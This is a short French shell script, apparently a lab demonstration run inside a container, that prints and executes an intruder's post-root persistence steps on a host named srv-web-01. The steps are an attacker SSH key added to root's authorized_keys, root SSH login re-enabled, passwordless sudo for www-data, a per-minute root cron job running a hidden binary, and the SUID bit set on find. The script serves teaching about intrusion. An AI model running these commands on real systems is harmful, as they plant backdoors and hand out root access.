#!/bin/sh
# Ce que ferait un intrus devenu root sur srv-web-01. Lancé dans le conteneur par lab.sh.
pause=${PAUSE:-4}

etape() {
    printf '\n\033[2m# %s\033[0m\n' "$1"
    printf '\033[1;31mroot@srv-web-01\033[0m:~# %s\n' "$2"
    sh -c "$2"
    sleep "$pause"
}

etape "Laisser sa propre clé, sous un nom rassurant" \
    "echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIExempleIntrus backup@srv' >> /root/.ssh/authorized_keys"
etape "Rouvrir SSH à root" \
    "sed -i 's/PermitRootLogin no/PermitRootLogin yes/' /etc/ssh/sshd_config"
etape "Donner tous les droits au compte du site" \
    "echo 'www-data ALL=(ALL) NOPASSWD: ALL' > /etc/sudoers.d/90-web"
etape "Revenir chaque minute" \
    "echo '* * * * * root /var/tmp/.cache/update' >> /etc/crontab"
etape "Piéger un programme sans changer un octet" \
    "chmod 4755 /usr/bin/find"
